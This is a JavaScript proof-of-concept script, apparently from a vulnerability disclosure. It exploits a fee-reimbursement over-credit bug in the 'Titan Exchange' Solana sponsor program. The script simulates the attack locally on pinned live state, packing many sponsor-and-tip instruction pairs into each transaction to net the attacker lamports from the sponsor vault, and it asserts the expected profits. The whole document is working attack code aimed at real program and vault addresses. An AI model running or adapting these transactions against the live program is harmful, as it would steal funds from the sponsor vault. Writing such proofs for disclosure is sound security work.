// Titan Exchange — SponsorTipPayment fee-reimbursement over-credit PoC.
// Loads the EXACT deployed sponsor program ELF and pinned live vault state into
// LiteSVM (no mainnet transactions are sent; local simulation only).
//
// Bug: SponsorTipPayment reimburses a fixed 1,005,000 lamports per instruction
// (1,000,000 tip + 5,000 tx-fee reimbursement). A transaction pays its 5,000
// lamport network fee only once, so packing N (sponsor + tip) pairs into one
// transaction yields the signer +5,000*(N-1) lamports while the sponsor vault
// loses 1,005,000*N. The per-wallet SponsorshipTracker quota (u16 at offset 32,
// live max 128; canonical backend value 25) is decremented once per call, so
// the per-tracker profit is bounded by 5,000*(quota-1) lamports.
const fs = require('fs');
const crypto = require('crypto');
const path = require('path');
const { LiteSVM, FailedTransactionMetadata } = require('litesvm');
const {
  PublicKey, Keypair, SystemProgram, Transaction, TransactionInstruction, ComputeBudgetProgram,
} = require('@solana/web3.js');

const SPONSOR = new PublicKey('sponsorKDrY6B1TXJQ5GKUdvGNSbSKRsW8UxGp82Q5Q');
const VAULT = new PublicKey('HSNvdhAEvXtNfMjE5h6qyVSQmqQ1weEhg8LFi8Z11vMn');
const SYSVAR = new PublicKey('Sysvar1nstructions1111111111111111111111111');
const TJZ = new PublicKey('TJzUUoKA3ngRDkgf6g42r2tv4uUNnf2S2mngawi61fi'); // allow-listed tip receiver
const SYS = new PublicKey('11111111111111111111111111111111');
const ELF_PATH = path.join(__dirname, 'sponsor_program.elf');
const STATE_PATH = path.join(__dirname, '..', 'evidence', 'sponsor_vault_state.json');

function setAcct(svm, addr, lamports, data, owner) {
  svm.setAccount({
    address: addr.toBase58 ? addr.toBase58() : addr,
    data: new Uint8Array(data),
    executable: false,
    lamports: BigInt(lamports),
    programAddress: owner.toBase58 ? owner.toBase58() : owner,
    space: BigInt(data.length),
  });
}
function lamportsOf(svm, pk) {
  const a = svm.getAccount(pk.toBase58());
  return a ? BigInt(a.lamports) : 0n;
}
function loadSvm(state, seed, quota = 25) {
  const svm = new LiteSVM();
  svm.withSysvars();
  const elf = fs.readFileSync(ELF_PATH);
  const sha = crypto.createHash('sha256').update(elf).digest('hex');
  if (sha !== state.sponsor_code_sha256) throw new Error('ELF hash mismatch: ' + sha);
  svm.addProgram(SPONSOR.toBase58(), elf);
  const attacker = Keypair.fromSeed(Buffer.from(seed));
  setAcct(svm, attacker.publicKey, 5_000_000_000n, Buffer.alloc(0), SYS);
  setAcct(svm, VAULT, BigInt(state.vault.lamports), Buffer.from(state.vault.data_hex, 'hex'), SPONSOR);
  const [tracker, bump] = PublicKey.findProgramAddressSync(
    [Buffer.from('sponsorship_tracker'), attacker.publicKey.toBuffer()], SPONSOR);
  const tdata = Buffer.alloc(36);
  attacker.publicKey.toBuffer().copy(tdata, 0);
  tdata.writeUInt16LE(quota, 32); tdata[34] = bump; tdata[35] = 0;
  setAcct(svm, tracker, 1_141_440n, tdata, SPONSOR);
  setAcct(svm, TJZ, 100n, Buffer.alloc(0), SYS);
  return { svm, attacker, tracker };
}
function sendPairs(svm, attacker, tracker, pairs) {
  svm.expireBlockhash();
  const ap = attacker.publicKey;
  const ixs = [ComputeBudgetProgram.setComputeUnitLimit({ units: 1_400_000 })];
  for (let i = 0; i < pairs; i++) {
    ixs.push(new TransactionInstruction({
      programId: SPONSOR,
      keys: [
        { pubkey: ap, isSigner: true, isWritable: true },
        { pubkey: VAULT, isSigner: false, isWritable: true },
        { pubkey: tracker, isSigner: false, isWritable: true },
        { pubkey: SYSVAR, isSigner: false, isWritable: false },
      ],
      data: Buffer.from([3]),
    }));
    ixs.push(SystemProgram.transfer({ fromPubkey: ap, toPubkey: TJZ, lamports: 1_000_000 }));
  }
  const tx = new Transaction({ feePayer: ap, recentBlockhash: svm.latestBlockhash() }).add(...ixs);
  tx.sign(attacker);
  const raw = tx.serialize();
  const preA = lamportsOf(svm, ap), preV = lamportsOf(svm, VAULT), preT = lamportsOf(svm, TJZ);
  const res = svm.inner.sendLegacyTransaction(raw);
  let err = null, logs = [];
  if (res instanceof FailedTransactionMetadata || (res && typeof res.err === 'function')) {
    err = String(res.err()); try { logs = res.meta().logs(); } catch (e) {}
  } else { logs = res.logs(); }
  const postA = lamportsOf(svm, ap), postV = lamportsOf(svm, VAULT), postT = lamportsOf(svm, TJZ);
  const acc = svm.getAccount(tracker.toBase58());
  const quota = acc ? Buffer.from(acc.data).readUInt16LE(32) : null;
  return {
    pairs, tx_bytes: raw.length, err,
    attacker_delta_lamports: (postA - preA).toString(),
    vault_delta_lamports: (postV - preV).toString(),
    tip_delta_lamports: (postT - preT).toString(),
    tracker_quota_after: quota,
    reimburse_cpis_logged: logs.filter((l) => l.includes('SponsorTipPayment')).length,
  };
}
function scenario(state, pairs, quota = 25, followupPairs = 0) {
  const { svm, attacker, tracker } = loadSvm(state, Buffer.alloc(32, 7), quota);
  const first = sendPairs(svm, attacker, tracker, pairs);
  let followup = null;
  if (followupPairs) followup = sendPairs(svm, attacker, tracker, followupPairs);
  return { quota_initial: quota, first, followup };
}
const state = JSON.parse(fs.readFileSync(STATE_PATH, 'utf8'));
// Live tracker quotas range up to 128; at most ~25 pairs fit in one 1232-byte tx.
function scenarioQuota128(state) {
  const { svm, attacker, tracker } = loadSvm(state, Buffer.alloc(32, 11), 128);
  const startA = lamportsOf(svm, attacker.publicKey), startV = lamportsOf(svm, VAULT);
  const batches = [25, 25, 25, 25, 25, 3]; // 128 total calls, 6 transactions
  const results = [];
  for (const n of batches) results.push(sendPairs(svm, attacker, tracker, n));
  const endA = lamportsOf(svm, attacker.publicKey), endV = lamportsOf(svm, VAULT);
  return {
    quota_initial: 128, batches,
    txs: results.length,
    all_ok: results.every((r) => r.err === null),
    attacker_delta_lamports: (endA - startA).toString(),
    vault_delta_lamports: (endV - startV).toString(),
    per_tx: results.map((r) => ({ pairs: r.pairs, attacker_delta_lamports: r.attacker_delta_lamports, vault_delta_lamports: r.vault_delta_lamports, quota_after: r.tracker_quota_after })),
  };
}
const scenarios = {
  one_pair: scenario(state, 1, 25),
  two_pairs: scenario(state, 2, 25),
  twenty_pairs: scenario(state, 20, 25),
  max_quota25_single_tx: scenario(state, 25, 25, 1),
  max_live_quota128_across_txs: scenarioQuota128(state),
};
const out = {
  target: 'titan-exchange',
  component: 'sponsor program (sponsorKDrY6B1TXJQ5GKUdvGNSbSKRsW8UxGp82Q5Q)',
  pinned_slot: state.slot,
  sponsor_elf_sha256: state.sponsor_code_sha256,
  vault_live_lamports: state.vault.lamports,
  precondition: 'attacker controls an onboarded wallet with initialized SponsorshipTracker PDA (12,052 live trackers; creation/recharge is gated to sponsor authority 46Nb3c42...)',
  scenarios,
};
const f = (k) => BigInt(scenarios[k].first.attacker_delta_lamports);
if (f('one_pair') !== 0n) throw new Error('N=1 expected net 0');
if (f('two_pairs') !== 5000n) throw new Error('N=2 expected +5000');
if (f('twenty_pairs') !== 95000n) throw new Error('N=20 expected +95000');
if (f('max_quota25_single_tx') !== 120000n) throw new Error('N=25 expected +120000');
if (BigInt(scenarios.max_quota25_single_tx.first.vault_delta_lamports) !== -25125000n) throw new Error('N=25 vault delta unexpected');
if (!scenarios.max_quota25_single_tx.followup || !scenarios.max_quota25_single_tx.followup.err) throw new Error('expected quota-0 followup to fail');
if (!scenarios.max_live_quota128_across_txs.all_ok) throw new Error('quota128 batches failed');
if (BigInt(scenarios.max_live_quota128_across_txs.attacker_delta_lamports) !== 610000n) throw new Error('quota128 expected +610000');
if (BigInt(scenarios.max_live_quota128_across_txs.vault_delta_lamports) !== -128640000n) throw new Error('quota128 vault delta unexpected');
out.summary = {
  bug: 'SponsorTipPayment over-reimburses 5,000 lamports per instruction because the transaction network fee is paid once per transaction while each call refunds 1,005,000 lamports against a 1,000,000 lamport tip.',
  attacker_delta_formula: '5000*(pairs-1) lamports per transaction; q-call single-tx max = 5000*(q-1) lamports for tracker quota q',
  max_per_quota25_tracker_lamports: '120000',
  max_live_quota128_tracker_lamports_multi_tx: '610000 (6 txs)',
  max_if_quota_unbounded_from_vault_lamports: ((BigInt(state.vault.lamports) / 1005000n) * 5000n).toString(),
  confirmed: true,
};
const outPath = process.env.TITAN_POC_OUT;
if (outPath) fs.writeFileSync(outPath, JSON.stringify(out, null, 1));
console.log(JSON.stringify(out, null, 1));
